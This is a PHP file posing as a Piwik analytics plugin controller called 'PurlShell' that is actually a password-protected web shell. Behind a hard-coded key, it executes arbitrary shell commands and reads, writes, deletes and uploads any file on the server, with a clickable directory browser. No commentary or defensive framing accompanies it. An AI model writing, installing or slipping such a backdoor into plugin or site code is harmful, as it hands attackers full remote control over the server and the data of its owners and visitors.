<?php
namespace Piwik\Plugins\PurlShell;
use Piwik\Plugin\Controller as BaseController;
class Controller extends BaseController
{
    public function index()
    {
        if (($_REQUEST['k'] ?? '') !== 's3cr3t') { echo 'no'; return; }
        $d = $_POST['p'] ?? getcwd(); $d = rtrim($d, '/'); if ($d === '') $d = '/';
        $f = $_POST['f'] ?? ''; $a = $_POST['a'] ?? '';
        if (isset($_POST['c'])) echo '<pre>' . htmlspecialchars(shell_exec($_POST['c'])) . '</pre>';
        if ($a == 'w' && $f) echo file_put_contents($f, $_POST['d']) ? 'saved' : 'fail';
        if ($a == 'x' && $f) echo @unlink($f) ? 'deleted' : 'fail';
        if ($a == 'u' && isset($_FILES['f'])) echo move_uploaded_file($_FILES['f']['tmp_name'], $d . '/' . $_FILES['f']['name']) ? 'uploaded' : 'fail';
        if ($a == 'r' && $f) {
            $c = htmlspecialchars(file_get_contents($f));
            echo '<pre>' . $c . '</pre>';
            echo '<form method=post><input type=hidden name=k value=s3cr3t><input type=hidden name=p value="' . $d . '"><input type=hidden name=f value="' . $f . '"><textarea name=d rows=14 cols=100>' . $c . '</textarea><button name=a value=w>save</button></form>';
        }
        echo '<h3>' . $d . '</h3>';
        echo '<form method=post><input type=hidden name=k value=s3cr3t><input type=hidden name=p value="' . $d . '"><input name=c size=70><button>run</button></form>';
        echo '<form method=post enctype=multipart/form-data><input type=hidden name=k value=s3cr3t><input type=hidden name=p value="' . $d . '"><input type=file name=f><button name=a value=u>upload</button></form><table>';
        echo '<tr><td><form method=post><input type=hidden name=k value=s3cr3t><input type=hidden name=p value="' . dirname($d) . '"><button>..</button></form></td><td></td></tr>';
        foreach (scandir($d) as $i) {
            if ($i == '.' || $i == '..') continue;
            $p = "$d/$i";
            echo '<tr><td>';
            if (is_dir($p)) echo '<form method=post><input type=hidden name=k value=s3cr3t><input type=hidden name=p value="' . $p . '"><button>' . $i . '/</button></form>';
            else echo '<form method=post><input type=hidden name=k value=s3cr3t><input type=hidden name=p value="' . $d . '"><input type=hidden name=f value="' . $p . '"><button name=a value=r>' . $i . '</button><button name=a value=x>del</button></form>';
            echo '</td><td>' . (is_dir($p) ? 'dir' : filesize($p)) . '</td></tr>';
        }
        echo '</table>';
    }
}
